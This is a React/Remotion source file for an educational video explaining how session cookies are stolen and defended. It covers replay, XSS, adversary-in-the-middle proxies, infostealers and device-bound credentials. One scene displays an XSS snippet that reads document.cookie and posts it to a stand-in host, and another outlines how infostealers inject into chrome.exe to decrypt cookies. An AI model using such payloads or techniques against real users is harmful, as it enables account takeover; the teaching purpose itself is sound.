import type { ComponentType, ReactNode } from "react";
import { AbsoluteFill } from "remotion";
import { easeOut, prog, revealStyle, typeText } from "../../anim";
import { Pane, SeqArrow, TokenMark, WireLine } from "../../components/Inspector";
import type { SceneProps } from "../../episode";
import { C, F, SID } from "../../theme";

// ── 1. HOOK: One header beats your password ───────────────────────────────────
const HookScene: React.FC<SceneProps> = ({ t, at }) => {
  const login = at("login");
  const header = at("header");
  const thesis = at("thesis");
  const credsDone = t >= header;

  return (
    <AbsoluteFill>
      {/* Left: editorial thesis */}
      <div style={{ position: "absolute", left: 96, top: 248, width: 690 }}>
        <div
          style={{
            fontFamily: F.mono,
            fontSize: 19,
            fontWeight: 500,
            letterSpacing: "0.1em",
            color: C.muted,
            marginBottom: 22,
            ...revealStyle(t, 0.1),
          }}
        >
          HTTP SESSION AUTHENTICATION
        </div>
        <h1
          style={{
            margin: 0,
            fontSize: 68,
            fontWeight: 600,
            lineHeight: 1.06,
            letterSpacing: "-0.03em",
            color: C.ink,
            ...revealStyle(t, 0.25),
          }}
        >
          One header beats your password.
        </h1>
        <div
          style={{
            width: `${easeOut(prog(t, header, 0.45)) * 72}px`,
            height: 4,
            background: C.accent,
            marginTop: 34,
            marginBottom: 30,
          }}
        />
        <p
          style={{
            margin: 0,
            fontSize: 29,
            lineHeight: 1.45,
            color: C.body,
            ...revealStyle(t, thesis),
          }}
        >
          After sign-in, every HTTP request trusts <TokenMark text={SID} /> alone — not your password, and not your
          six-digit code.
        </p>
      </div>

      {/* Right: live HTTP/2 exchange */}
      <Pane
        title="HTTP/2 WIRE · example.com:443"
        meta="TLS 1.3"
        style={{ position: "absolute", left: 856, top: 196, width: 968, height: 676, ...revealStyle(t, 0.35) }}
      >
        {/* Step 1: Login request */}
        <div style={{ ...revealStyle(t, login) }}>
          <div style={{ fontFamily: F.mono, fontSize: 17, fontWeight: 600, color: C.muted, marginBottom: 8 }}>
            → REQUEST 1 · SIGN-IN
          </div>
          <WireLine label="POST" value="/login HTTP/2" dim={credsDone} />
          <WireLine label="Host:" value="example.com" dim={credsDone} />
          <WireLine
            label="body:"
            value="user=alex&pass=••••••••••••&totp=482917"
            dim={credsDone}
            strike={credsDone}
          />
        </div>

        {/* Step 2: Response issuing Set-Cookie */}
        <div
          style={{
            marginTop: 28,
            paddingTop: 24,
            borderTop: `1px solid ${C.lineSoft}`,
            ...revealStyle(t, header),
          }}
        >
          <div style={{ fontFamily: F.mono, fontSize: 17, fontWeight: 600, color: C.accentInk, marginBottom: 8 }}>
            ← RESPONSE 1 · SESSION ISSUED
          </div>
          <WireLine label="HTTP/2" value="200 OK" />
          <WireLine
            label="Set-Cookie:"
            value={`${SID}; Path=/; Secure`}
            tone="accent"
            t={t}
            highlightAt={header + 0.4}
          />
        </div>

        {/* Step 3: Subsequent request carrying only Cookie */}
        <div
          style={{
            marginTop: 28,
            paddingTop: 24,
            borderTop: `1px solid ${C.lineSoft}`,
            ...revealStyle(t, thesis),
          }}
        >
          <div style={{ fontFamily: F.mono, fontSize: 17, fontWeight: 600, color: C.muted, marginBottom: 8 }}>
            → REQUEST 2..N · EVERY REQUEST AFTER
          </div>
          <WireLine label="GET" value="/account/settings HTTP/2" />
          <WireLine label="Cookie:" value={SID} tone="accent" t={t} highlightAt={thesis + 0.45} />
          <WireLine label="Auth:" value="password not sent · 2FA not requested" dim />
        </div>
      </Pane>
    </AbsoluteFill>
  );
};

// ── 2. BEARER REPLAY: Identical header, two machines ──────────────────────────
const BearerScene: React.FC<SceneProps> = ({ t, at }) => {
  const replay = at("replay");
  const nomfa = at("nomfa");
  const arrowP = easeOut(prog(t, replay + 1.4, 0.7));

  return (
    <AbsoluteFill>
      <div style={{ position: "absolute", left: 96, top: 88, maxWidth: 1400, ...revealStyle(t, 0.1) }}>
        <h2 style={{ margin: 0, fontSize: 52, fontWeight: 600, letterSpacing: "-0.025em", color: C.ink }}>
          The server checks the token, not the machine.
        </h2>
      </div>

      {/* Left: Legitimate browser */}
      <Pane
        title="CLIENT A · YOUR BROWSER"
        meta="Chicago, US · Chrome 146"
        style={{ position: "absolute", left: 96, top: 236, width: 790, height: 616, ...revealStyle(t, replay) }}
      >
        <div style={{ fontFamily: F.mono, fontSize: 17, fontWeight: 600, color: C.muted, marginBottom: 10 }}>
          → REQUEST
        </div>
        <WireLine label="GET" value="/api/account/export HTTP/2" />
        <WireLine label="Host:" value="example.com" />
        <WireLine label="IP:" value="198.51.100.14" dim />
        <WireLine label="Cookie:" value={SID} tone="accent" t={t} highlightAt={replay + 0.5} />

        <div style={{ marginTop: 34, paddingTop: 26, borderTop: `1px solid ${C.lineSoft}` }}>
          <div style={{ fontFamily: F.mono, fontSize: 17, fontWeight: 600, color: C.muted, marginBottom: 10 }}>
            ← SERVER RESPONSE
          </div>
          <WireLine label="Status:" value="HTTP/2 200 OK" tone="accent" />
          <WireLine label="Auth:" value="session_cookie (valid)" />
          <WireLine label="MFA:" value="not invoked" dim />
        </div>
      </Pane>

      {/* Center copy connector aligned with the Cookie header row */}
      <svg width={1920} height={1080} style={{ position: "absolute", inset: 0, pointerEvents: "none" }}>
        {arrowP > 0.01 && (
          <>
            <line x1={890} y1={488} x2={890 + 136 * arrowP} y2={488} stroke={C.danger} strokeWidth={3} />
            {arrowP > 0.85 && <polygon points="1032,488 1018,480 1018,496" fill={C.danger} />}
          </>
        )}
      </svg>
      {arrowP > 0.15 && (
        <div
          style={{
            position: "absolute",
            left: 886,
            width: 148,
            top: 450,
            textAlign: "center",
            fontFamily: F.mono,
            fontSize: 18,
            fontWeight: 600,
            color: C.dangerInk,
            opacity: arrowP,
          }}
        >
          COPIED
        </div>
      )}

      {/* Right: Attacker replay */}
      <Pane
        title="CLIENT B · ATTACKER MACHINE"
        meta="Bucharest, RO · curl/8.7.1"
        tone="danger"
        style={{ position: "absolute", left: 1034, top: 236, width: 790, height: 616, ...revealStyle(t, replay + 1.8) }}
      >
        <div style={{ fontFamily: F.mono, fontSize: 17, fontWeight: 600, color: C.dangerInk, marginBottom: 10 }}>
          → REPLAYED REQUEST
        </div>
        <WireLine label="GET" value="/api/account/export HTTP/2" />
        <WireLine label="Host:" value="example.com" />
        <WireLine label="IP:" value="203.0.113.88" dim />
        <WireLine label="Cookie:" value={SID} tone="danger" t={t} highlightAt={replay + 2.3} />

        <div
          style={{
            marginTop: 34,
            paddingTop: 26,
            borderTop: `1px solid ${C.lineSoft}`,
            ...revealStyle(t, replay + 3.8),
          }}
        >
          <div style={{ fontFamily: F.mono, fontSize: 17, fontWeight: 600, color: C.dangerInk, marginBottom: 10 }}>
            ← SERVER RESPONSE
          </div>
          <WireLine label="Status:" value="HTTP/2 200 OK" tone="danger" t={t} highlightAt={replay + 4.0} />
          <WireLine label="Auth:" value="session_cookie (valid)" />
          <WireLine
            label="MFA:"
            value="SKIPPED — login already completed"
            tone={t >= nomfa ? "danger" : "plain"}
            t={t}
            highlightAt={nomfa + 0.3}
          />
        </div>
      </Pane>
    </AbsoluteFill>
  );
};

// ── 3. XSS vs HttpOnly: DevTools split ────────────────────────────────────────
const XssScene: React.FC<SceneProps> = ({ t, at }) => {
  const scriptAt = at("script");
  const httpOnlyAt = at("httponly");
  const isProtected = t >= httpOnlyAt;

  const cmd1 = typeText("document.cookie", t, scriptAt + 1.4, 0.9);
  const cmd2 = typeText("document.cookie", t, httpOnlyAt + 2.2, 0.9);

  const codeLines = [
    "<script>",
    "  const stolen = document.cookie;",
    '  fetch("https://c2.example/log", {',
    '    method: "POST",',
    "    body: stolen",
    "  });",
    "</script>",
  ];

  return (
    <AbsoluteFill>
      <div style={{ position: "absolute", left: 96, top: 82, ...revealStyle(t, 0.1) }}>
        <h2 style={{ margin: 0, fontSize: 50, fontWeight: 600, letterSpacing: "-0.025em", color: C.ink }}>
          In the browser: XSS reads <span style={{ fontFamily: F.mono, fontSize: 46 }}>document.cookie</span>
        </h2>
      </div>

      {/* Top full-width Set-Cookie header inspector */}
      <Pane
        title="HTTP RESPONSE HEADER · example.com/login"
        meta={isProtected ? "PROTECTED" : "EXPOSED TO JS"}
        tone={isProtected ? "accent" : "plain"}
        style={{ position: "absolute", left: 96, top: 184, width: 1728, height: 132, ...revealStyle(t, scriptAt) }}
        bodyStyle={{ display: "flex", alignItems: "center", padding: "0 24px" }}
      >
        <div style={{ fontFamily: F.mono, fontSize: 26, display: "flex", alignItems: "center", gap: 10, flexWrap: "wrap" }}>
          <span style={{ color: C.muted, fontWeight: 500 }}>Set-Cookie:</span>
          <span style={{ color: C.ink, fontWeight: 600 }}>{SID}; Path=/; Secure</span>
          {isProtected && (
            <span style={{ ...revealStyle(t, httpOnlyAt + 0.2, 4, 0.3) }}>
              <TokenMark text="; HttpOnly" tone="accent" />
            </span>
          )}
        </div>
      </Pane>

      {/* Bottom left: injected XSS payload */}
      <Pane
        title="INJECTED SCRIPT · example.com/comments"
        meta={isProtected ? "BLOCKED" : "ACTIVE"}
        tone={isProtected ? "plain" : "danger"}
        style={{ position: "absolute", left: 96, top: 348, width: 836, height: 616, ...revealStyle(t, scriptAt + 0.3) }}
        bodyStyle={{ background: C.codeBg, padding: "28px 24px" }}
      >
        {codeLines.map((line, idx) => {
          const hit = idx === 1;
          return (
            <div
              key={idx}
              style={{
                display: "flex",
                gap: 22,
                fontFamily: F.mono,
                fontSize: 23,
                lineHeight: 1.75,
                padding: "2px 10px",
                borderRadius: 4,
                background: hit ? (isProtected ? C.lineSoft : C.dangerSoft) : "transparent",
                opacity: isProtected && idx >= 2 && idx <= 5 ? 0.45 : 1,
              }}
            >
              <span style={{ color: C.muted, width: 28, textAlign: "right", userSelect: "none" }}>0{idx + 1}</span>
              <span
                style={{
                  color: hit ? (isProtected ? C.body : C.dangerInk) : C.ink,
                  fontWeight: hit ? 600 : 400,
                  whiteSpace: "pre",
                }}
              >
                {line}
              </span>
            </div>
          );
        })}
        <div
          style={{
            marginTop: 40,
            paddingTop: 22,
            borderTop: `1px solid ${C.lineSoft}`,
            fontFamily: F.sans,
            fontSize: 22,
            lineHeight: 1.45,
            color: C.body,
          }}
        >
          Runs inside the victim&apos;s own origin (<span style={{ fontFamily: F.mono }}>example.com</span>), so the
          same-origin policy does not stop it.
        </div>
      </Pane>

      {/* Bottom right: DevTools Console output before & after HttpOnly */}
      <Pane
        title="DEVTOOLS · CONSOLE"
        meta="example.com"
        style={{ position: "absolute", left: 964, top: 348, width: 860, height: 616, ...revealStyle(t, scriptAt + 0.8) }}
      >
        {/* Stage 1: Without HttpOnly */}
        <div style={{ opacity: isProtected ? 0.42 : 1 }}>
          <div style={{ fontFamily: F.mono, fontSize: 17, fontWeight: 600, color: C.muted, marginBottom: 10 }}>
            WITHOUT HttpOnly
          </div>
          <div style={{ fontFamily: F.mono, fontSize: 24, color: C.ink, marginBottom: 8 }}>
            <span style={{ color: C.muted }}>&gt; </span>
            {cmd1}
          </div>
          {t >= scriptAt + 2.4 && (
            <div style={{ ...revealStyle(t, scriptAt + 2.4, 4, 0.25) }}>
              <WireLine label="<" value={`"${SID}"`} tone="danger" />
              <WireLine label="NET" value="POST https://c2.example/log  204  (exfiltrated)" tone="danger" />
            </div>
          )}
        </div>

        {/* Stage 2: With HttpOnly */}
        <div
          style={{
            marginTop: 44,
            paddingTop: 32,
            borderTop: `1px solid ${C.lineSoft}`,
            ...revealStyle(t, httpOnlyAt + 1.4),
          }}
        >
          <div style={{ fontFamily: F.mono, fontSize: 17, fontWeight: 600, color: C.accentInk, marginBottom: 10 }}>
            WITH HttpOnly
          </div>
          <div style={{ fontFamily: F.mono, fontSize: 24, color: C.ink, marginBottom: 8 }}>
            <span style={{ color: C.muted }}>&gt; </span>
            {cmd2}
          </div>
          {t >= httpOnlyAt + 3.3 && (
            <div style={{ ...revealStyle(t, httpOnlyAt + 3.3, 4, 0.25) }}>
              <WireLine label="<" value='""  (empty string)' tone="accent" t={t} highlightAt={httpOnlyAt + 3.3} />
              <WireLine
                label="HTTP"
                value="Cookie still sent on requests (hidden from JS)"
                style={{ marginTop: 10 }}
              />
            </div>
          )}
        </div>
      </Pane>
    </AbsoluteFill>
  );
};

// ── 4. AITM PROXY: 3-lane sequence diagram + WebAuthn origin check ────────────
const AitmScene: React.FC<SceneProps> = ({ t, at }) => {
  const httpsAt = at("https");
  const proxyAt = at("proxy");
  const passkeyAt = at("passkey");

  const X1 = 276;
  const X2 = 960;
  const X3 = 1644;

  const laneBox = (x: number, title: string, sub: string, danger = false) => (
    <div
      style={{
        position: "absolute",
        left: x - 180,
        top: 226,
        width: 360,
        padding: "16px 20px",
        background: danger ? C.dangerSoft : C.surface,
        border: `1.5px solid ${danger ? C.danger : C.line}`,
        borderRadius: 6,
        textAlign: "center",
      }}
    >
      <div
        style={{
          fontFamily: F.mono,
          fontSize: 19,
          fontWeight: 600,
          color: danger ? C.dangerInk : C.ink,
          letterSpacing: "0.04em",
        }}
      >
        {title}
      </div>
      <div style={{ fontFamily: F.mono, fontSize: 17, color: danger ? C.dangerInk : C.muted, marginTop: 4 }}>
        {sub}
      </div>
    </div>
  );

  return (
    <AbsoluteFill>
      <div style={{ position: "absolute", left: 96, top: 76, ...revealStyle(t, 0.1) }}>
        <h2 style={{ margin: 0, fontSize: 50, fontWeight: 600, letterSpacing: "-0.025em", color: C.ink }}>
          On the wire: adversary-in-the-middle proxies
        </h2>
        <div
          style={{
            marginTop: 10,
            fontFamily: F.mono,
            fontSize: 20,
            color: C.muted,
            display: "flex",
            gap: 14,
            alignItems: "center",
            ...revealStyle(t, httpsAt),
          }}
        >
          <span style={{ textDecoration: t >= httpsAt + 2.6 ? "line-through" : "none" }}>
            http:// plaintext Wi-Fi sniffing
          </span>
          <span>→</span>
          <span style={{ color: C.body }}>mostly eliminated by HTTPS + Secure flag</span>
        </div>
      </div>

      {/* Lifelines */}
      <svg width={1920} height={1080} style={{ position: "absolute", inset: 0, pointerEvents: "none" }}>
        {[X1, X2, X3].map((x, idx) => (
          <line
            key={x}
            x1={x}
            y1={314}
            x2={x}
            y2={816}
            stroke={idx === 1 && t >= proxyAt ? C.danger : C.line}
            strokeWidth={2}
            strokeDasharray="6 6"
            opacity={idx === 1 ? easeOut(prog(t, proxyAt - 0.3, 0.5)) : easeOut(prog(t, httpsAt + 0.3, 0.5))}
          />
        ))}
      </svg>

      {/* Endpoint headers */}
      <div style={{ opacity: easeOut(prog(t, httpsAt + 0.2, 0.5)) }}>
        {laneBox(X1, "VICTIM BROWSER", "connects over HTTPS")}
        {laneBox(X3, "REAL ORIGIN", "example.com")}
      </div>
      <div style={{ opacity: easeOut(prog(t, proxyAt - 0.3, 0.5)) }}>
        {laneBox(X2, "AITM REVERSE PROXY", "login-example[.]net", true)}
      </div>

      {/* Direct encrypted HTTPS wire during intro, fades once proxy inserts */}
      {t < proxyAt + 0.4 && (
        <div style={{ opacity: 1 - easeOut(prog(t, proxyAt - 0.3, 0.5)) }}>
          <SeqArrow
            x1={X1 + 10}
            x2={X3 - 10}
            y={420}
            label="HTTPS (TLS 1.3) · Cookie: Secure"
            sub="encrypted end-to-end — passive Wi-Fi sniffing sees ciphertext only"
            tone="accent"
            progress={prog(t, httpsAt + 1.2, 1.0)}
          />
        </div>
      )}

      {/* Sequence arrows */}
      <SeqArrow
        x1={X1 + 10}
        x2={X2 - 10}
        y={386}
        label="TLS 1.3 · POST /login"
        sub="password + TOTP 482917"
        progress={prog(t, proxyAt + 1.4, 0.9)}
      />
      <SeqArrow
        x1={X2 + 10}
        x2={X3 - 10}
        y={442}
        label="TLS 1.3 · POST /login (relayed)"
        sub="valid credentials + live TOTP"
        tone="danger"
        progress={prog(t, proxyAt + 3.4, 0.9)}
      />
      <SeqArrow
        x1={X3 - 10}
        x2={X2 + 10}
        y={542}
        label="200 OK · Set-Cookie"
        sub={SID}
        tone="accent"
        progress={prog(t, proxyAt + 5.8, 0.9)}
      />
      <SeqArrow
        x1={X2 - 10}
        x2={X1 + 10}
        y={598}
        label="200 OK · Set-Cookie"
        sub={`${SID} (victim sees normal login)`}
        progress={prog(t, proxyAt + 7.4, 0.9)}
      />

      {/* Proxy capture terminal sitting on the middle lane */}
      <Pane
        title="PROXY CAPTURE LOG"
        meta="STOLEN"
        tone="danger"
        style={{
          position: "absolute",
          left: X2 - 260,
          top: 664,
          width: 520,
          height: 146,
          ...revealStyle(t, proxyAt + 6.9),
        }}
        bodyStyle={{ padding: "14px 20px", background: C.dangerSoft }}
      >
        <div style={{ fontFamily: F.mono, fontSize: 19, color: C.dangerInk, lineHeight: 1.55 }}>
          <div>[captured] target=example.com</div>
          <div style={{ fontWeight: 600 }}>cookie: {SID}</div>
        </div>
      </Pane>

      {/* Bottom passkey origin check */}
      <Pane
        title="DEFENSE · WEBAUTHN / PASSKEY ORIGIN BINDING"
        meta="RELAY BROKEN"
        tone="accent"
        style={{
          position: "absolute",
          left: 96,
          top: 854,
          width: 1728,
          height: 132,
          ...revealStyle(t, passkeyAt),
        }}
        bodyStyle={{ display: "flex", alignItems: "center", justifyContent: "space-between", padding: "0 24px" }}
      >
        <div style={{ fontFamily: F.mono, fontSize: 22, color: C.ink }}>
          browser origin <TokenMark text="login-example.net" tone="danger" /> ≠ expected rpId{" "}
          <TokenMark text="example.com" tone="accent" />
        </div>
        <div style={{ fontFamily: F.mono, fontSize: 21, fontWeight: 600, color: C.accentInk }}>
          → browser refuses to sign; no cookie is ever issued
        </div>
      </Pane>
    </AbsoluteFill>
  );
};

// ── 5. INFOSTEALERS: Chrome SQLite Cookies + v20 ABE + Process Injection ──────
const InfostealerScene: React.FC<SceneProps> = ({ t, at }) => {
  const sqliteAt = at("sqlite");
  const abeAt = at("abe");
  const injectAt = at("inject");

  const rows = [
    { host: ".example.com", name: "sid", val: "v20:9f84c17a04e2b918…", target: true },
    { host: ".github.com", name: "user_session", val: "v20:3a11e9d04c187a02…", target: false },
    { host: ".mail.example", name: "auth_token", val: "v20:7c02b851f9041d6c…", target: false },
    { host: ".cloud.example", name: "_console_sid", val: "v20:e419f02a83c56b11…", target: false },
  ];

  return (
    <AbsoluteFill>
      <div style={{ position: "absolute", left: 96, top: 76, ...revealStyle(t, 0.1) }}>
        <h2 style={{ margin: 0, fontSize: 50, fontWeight: 600, letterSpacing: "-0.025em", color: C.ink }}>
          On disk: infostealers target Chrome&apos;s cookie store
        </h2>
      </div>

      {/* Exact Windows path strip */}
      <div
        style={{
          position: "absolute",
          left: 96,
          top: 158,
          right: 96,
          padding: "12px 20px",
          background: C.surface,
          border: `1px solid ${C.line}`,
          borderRadius: 6,
          fontFamily: F.mono,
          fontSize: 21,
          color: C.body,
          ...revealStyle(t, sqliteAt),
        }}
      >
        <span style={{ color: C.muted, marginRight: 14 }}>WINDOWS PATH</span>
        <span style={{ color: C.ink, fontWeight: 500 }}>
          %LOCALAPPDATA%\Google\Chrome\User Data\Default\Network\Cookies
        </span>
      </div>

      {/* Left: SQLite cookies table + ABE explanation */}
      <Pane
        title="SQLITE3 · cookies table"
        meta="Chrome 127+ (Windows)"
        style={{ position: "absolute", left: 96, top: 238, width: 1020, height: 734, ...revealStyle(t, sqliteAt + 0.4) }}
        bodyStyle={{ padding: 0, display: "flex", flexDirection: "column" }}
      >
        <div
          style={{
            padding: "16px 24px",
            background: C.codeBg,
            borderBottom: `1px solid ${C.lineSoft}`,
            fontFamily: F.mono,
            fontSize: 19,
            color: C.muted,
          }}
        >
          SELECT host_key, name, encrypted_value FROM cookies;
        </div>

        {/* Table header */}
        <div
          style={{
            display: "grid",
            gridTemplateColumns: "235px 195px 1fr",
            padding: "14px 24px",
            borderBottom: `1px solid ${C.line}`,
            fontFamily: F.mono,
            fontSize: 17,
            fontWeight: 600,
            color: C.muted,
          }}
        >
          <div>host_key</div>
          <div>name</div>
          <div>encrypted_value</div>
        </div>

        {/* Rows */}
        {rows.map((r) => (
          <div
            key={r.host}
            style={{
              display: "grid",
              gridTemplateColumns: "235px 195px 1fr",
              padding: "18px 24px",
              borderBottom: `1px solid ${C.lineSoft}`,
              fontFamily: F.mono,
              fontSize: 20,
              background: r.target ? C.accentSoft : "transparent",
              color: r.target ? C.accentInk : C.body,
              fontWeight: r.target ? 600 : 400,
            }}
          >
            <div>{r.host}</div>
            <div>{r.name}</div>
            <div>
              {t >= abeAt && r.target ? (
                <>
                  <TokenMark text="v20:" tone="accent" />
                  <span>{r.val.slice(4)}</span>
                </>
              ) : (
                r.val
              )}
            </div>
          </div>
        ))}

        {/* ABE annotation inside left pane */}
        <div
          style={{
            marginTop: "auto",
            padding: "24px 28px",
            background: C.chrome,
            borderTop: `1px solid ${C.line}`,
            ...revealStyle(t, abeAt),
          }}
        >
          <div style={{ fontFamily: F.mono, fontSize: 17, fontWeight: 600, color: C.accentInk, marginBottom: 8 }}>
            CHROME 127 · APP-BOUND ENCRYPTION (v20)
          </div>
          <div style={{ fontSize: 22, lineHeight: 1.45, color: C.body }}>
            The decryption key is tied to <span style={{ fontFamily: F.mono, color: C.ink }}>chrome.exe</span>&apos;s
            identity via Windows IElevator — stopping simple offline file copies.
          </div>
        </div>
      </Pane>

      {/* Right top: Offline decryption blocked */}
      <Pane
        title="OFFLINE COPY · stealer.exe"
        meta="BLOCKED BY ABE"
        tone="accent"
        style={{ position: "absolute", left: 1152, top: 238, width: 672, height: 326, ...revealStyle(t, abeAt + 1.2) }}
      >
        <WireLine label="1." value="Copy Network\Cookies to temp dir" />
        <WireLine label="2." value="Call IElevator::DecryptData(key)" />
        <WireLine
          label="→"
          value="DENIED (caller != chrome.exe)"
          tone="accent"
          t={t}
          highlightAt={abeAt + 2.4}
          style={{ marginTop: 14 }}
        />
      </Pane>

      {/* Right bottom: Process injection bypass */}
      <Pane
        title="IN-PROCESS INJECTION · Lumma / StealC"
        meta="BYPASSED"
        tone="danger"
        style={{ position: "absolute", left: 1152, top: 598, width: 672, height: 374, ...revealStyle(t, injectAt) }}
      >
        <WireLine label="1." value="Inject code into running chrome.exe" />
        <WireLine label="2." value="Decrypt v20 key inside browser process" />
        <WireLine
          label="3."
          value={`Export plaintext ${SID}`}
          tone="danger"
          t={t}
          highlightAt={injectAt + 2.4}
          style={{ marginTop: 14 }}
        />
        <div style={{ marginTop: 18, fontSize: 20, color: C.dangerInk, lineHeight: 1.4 }}>
          File encryption alone can&apos;t win once malware shares the same OS account.
        </div>
      </Pane>
    </AbsoluteFill>
  );
};

// ── 6. PROTOCOL FIX: Device Bound Session Credentials (DBSC) ──────────────────
const DbscScene: React.FC<SceneProps> = ({ t, at }) => {
  const regAt = at("register");
  const tpmAt = at("tpm");
  const rejectAt = at("reject");

  const stepBox = (
    step: string,
    heading: string,
    body: ReactNode,
    showAt: number,
    tone: "plain" | "accent" | "danger" = "plain",
  ) => (
    <div
      style={{
        flex: 1,
        padding: "24px 26px",
        background: tone === "accent" ? C.accentSoft : tone === "danger" ? C.dangerSoft : C.codeBg,
        border: `1px solid ${tone === "accent" ? C.accent : tone === "danger" ? C.danger : C.lineSoft}`,
        borderRadius: 6,
        display: "flex",
        flexDirection: "column",
        justifyContent: "center",
        ...revealStyle(t, showAt),
      }}
    >
      <div
        style={{
          fontFamily: F.mono,
          fontSize: 17,
          fontWeight: 600,
          color: tone === "accent" ? C.accentInk : tone === "danger" ? C.dangerInk : C.muted,
          marginBottom: 8,
        }}
      >
        {step}
      </div>
      <div style={{ fontSize: 25, fontWeight: 600, color: C.ink, marginBottom: 12 }}>{heading}</div>
      <div style={{ fontFamily: F.mono, fontSize: 20, lineHeight: 1.55, color: C.body }}>{body}</div>
    </div>
  );

  const stepArrow = (showAt: number, color: string) => (
    <div
      style={{
        display: "flex",
        alignItems: "center",
        fontFamily: F.mono,
        fontSize: 26,
        fontWeight: 600,
        color,
        ...revealStyle(t, showAt, 0, 0.25),
      }}
    >
      →
    </div>
  );

  return (
    <AbsoluteFill>
      <div style={{ position: "absolute", left: 96, top: 76, ...revealStyle(t, 0.1) }}>
        <h2 style={{ margin: 0, fontSize: 50, fontWeight: 600, letterSpacing: "-0.025em", color: C.ink }}>
          The protocol fix: bind the session to hardware
        </h2>
        <div style={{ marginTop: 10, fontFamily: F.mono, fontSize: 20, color: C.muted }}>
          Device Bound Session Credentials (DBSC) · GA in Chrome 146 on Windows (April 2026)
        </div>
      </div>

      {/* Row 1: Registration & TPM binding */}
      <Pane
        title="1. REGISTRATION AT SIGN-IN · CHROME + TPM 2.0 ↔ example.com"
        meta="HARDWARE-BOUND"
        tone="accent"
        style={{ position: "absolute", left: 96, top: 218, width: 1728, height: 356, ...revealStyle(t, regAt) }}
        bodyStyle={{ display: "flex", gap: 18, alignItems: "stretch", padding: "24px" }}
      >
        {stepBox(
          "STEP 1 · SERVER HEADER",
          "Advertise DBSC at login",
          <>
            <span style={{ color: C.accentInk, fontWeight: 600 }}>Secure-Session-Registration:</span>
            <br />
            (ES256); path=&quot;/refresh&quot;
          </>,
          regAt + 2.5,
          "accent",
        )}
        {stepArrow(tpmAt + 1.0, C.accent)}
        {stepBox(
          "STEP 2 · HARDWARE KEY",
          "Lock private key in TPM",
          <>
            TPM generates (pubKey, privKey)
            <br />
            <span style={{ color: C.ink, fontWeight: 600 }}>privKey: non-exportable</span>
            <br />
            pubKey → registered on server
          </>,
          tpmAt + 1.2,
        )}
        {stepArrow(tpmAt + 4.6, C.accent)}
        {stepBox(
          "STEP 3 · SHORT COOKIE",
          "Short-lived session token",
          <>
            Set-Cookie: <TokenMark text={SID} />
            <br />
            Expires quickly; Chrome signs a TPM challenge at /refresh to renew it.
          </>,
          tpmAt + 4.8,
        )}
      </Pane>

      {/* Row 2: Attacker replay fails */}
      <Pane
        title="2. REPLAY AFTER THEFT · ATTACKER MACHINE → example.com"
        meta="401 UNAUTHORIZED"
        tone="danger"
        style={{ position: "absolute", left: 96, top: 608, width: 1728, height: 356, ...revealStyle(t, rejectAt) }}
        bodyStyle={{ display: "flex", gap: 18, alignItems: "stretch", padding: "24px" }}
      >
        {stepBox(
          "STEP 1 · STOLEN COOKIE EXPIRES",
          "Attacker hits /refresh",
          <>
            POST /refresh HTTP/2
            <br />
            Cookie: {SID}
            <br />
            <span style={{ color: C.muted }}>(copied from infected host)</span>
          </>,
          rejectAt + 0.5,
        )}
        {stepArrow(rejectAt + 2.6, C.danger)}
        {stepBox(
          "STEP 2 · SERVER CHALLENGE",
          "Prove possession of key",
          <>
            <span style={{ color: C.ink, fontWeight: 600 }}>Secure-Session-Challenge:</span>
            <br />
            &quot;9b41e7…&quot;; id=&quot;sess_01&quot;
            <br />
            Sign nonce with bound ES256 key
          </>,
          rejectAt + 2.8,
        )}
        {stepArrow(rejectAt + 4.6, C.danger)}
        {stepBox(
          "STEP 3 · NO TPM KEY",
          "Refresh rejected",
          <>
            <span style={{ color: C.dangerInk, fontWeight: 600, fontSize: 22 }}>HTTP/2 401 Unauthorized</span>
            <br />
            Private key never left the victim&apos;s hardware. Stolen cookie dies.
          </>,
          rejectAt + 4.8,
          "danger",
        )}
      </Pane>
    </AbsoluteFill>
  );
};

// ── 7. CLOSING: Final thesis + verifiable primary sources ─────────────────────
const ClosingScene: React.FC<SceneProps> = ({ t, at }) => {
  const closeAt = at("close");
  const sources = [
    {
      title: "W3C Device Bound Session Credentials (Draft)",
      detail: "w3.org/TR/dbsc · Secure-Session-Registration & Secure-Session-Challenge",
    },
    {
      title: "Google Security Blog (Jul 2024 & Apr 2026)",
      detail: "Chrome 127 App-Bound Encryption (v20) · Chrome 146 DBSC GA on Windows",
    },
    {
      title: "Microsoft Entra Security Guidance",
      detail: "Defeating Adversary-in-the-Middle (AiTM) Phishing & Token Theft",
    },
    {
      title: "IETF RFC 6265",
      detail: "HTTP State Management Mechanism (HttpOnly, Secure, SameSite)",
    },
  ];

  return (
    <AbsoluteFill>
      <div style={{ position: "absolute", left: 140, top: 190, width: 1620 }}>
        <div
          style={{
            fontSize: 58,
            fontWeight: 500,
            lineHeight: 1.24,
            letterSpacing: "-0.025em",
            color: C.body,
            ...revealStyle(t, closeAt),
          }}
        >
          Passwords guard the front door.
        </div>
        <div
          style={{
            fontSize: 58,
            fontWeight: 600,
            lineHeight: 1.24,
            letterSpacing: "-0.025em",
            color: C.ink,
            marginTop: 12,
            ...revealStyle(t, closeAt + 1.9),
          }}
        >
          Session cookies are the key left inside —
        </div>
        <div
          style={{
            fontSize: 58,
            fontWeight: 600,
            lineHeight: 1.24,
            letterSpacing: "-0.025em",
            color: C.accent,
            marginTop: 12,
            ...revealStyle(t, closeAt + 4.3),
          }}
        >
          until the session itself is bound to the device.
        </div>
      </div>

      {/* Sources & specs block */}
      <div
        style={{
          position: "absolute",
          left: 140,
          right: 140,
          top: 616,
          paddingTop: 34,
          borderTop: `1.5px solid ${C.line}`,
          ...revealStyle(t, closeAt + 1.2),
        }}
      >
        <div
          style={{
            fontFamily: F.mono,
            fontSize: 18,
            fontWeight: 600,
            letterSpacing: "0.1em",
            color: C.muted,
            marginBottom: 24,
          }}
        >
          PRIMARY SOURCES & SPECIFICATIONS
        </div>
        <div style={{ display: "grid", gridTemplateColumns: "1fr 1fr", gap: "24px 64px" }}>
          {sources.map((s) => (
            <div key={s.title}>
              <div style={{ fontSize: 22, fontWeight: 600, color: C.ink }}>{s.title}</div>
              <div style={{ fontFamily: F.mono, fontSize: 18, color: C.muted, marginTop: 4 }}>{s.detail}</div>
            </div>
          ))}
        </div>
      </div>
    </AbsoluteFill>
  );
};

export const SCENES: Record<string, ComponentType<SceneProps>> = {
  hook: HookScene,
  bearer: BearerScene,
  xss: XssScene,
  aitm: AitmScene,
  infostealer: InfostealerScene,
  dbsc: DbscScene,
  closing: ClosingScene,
};
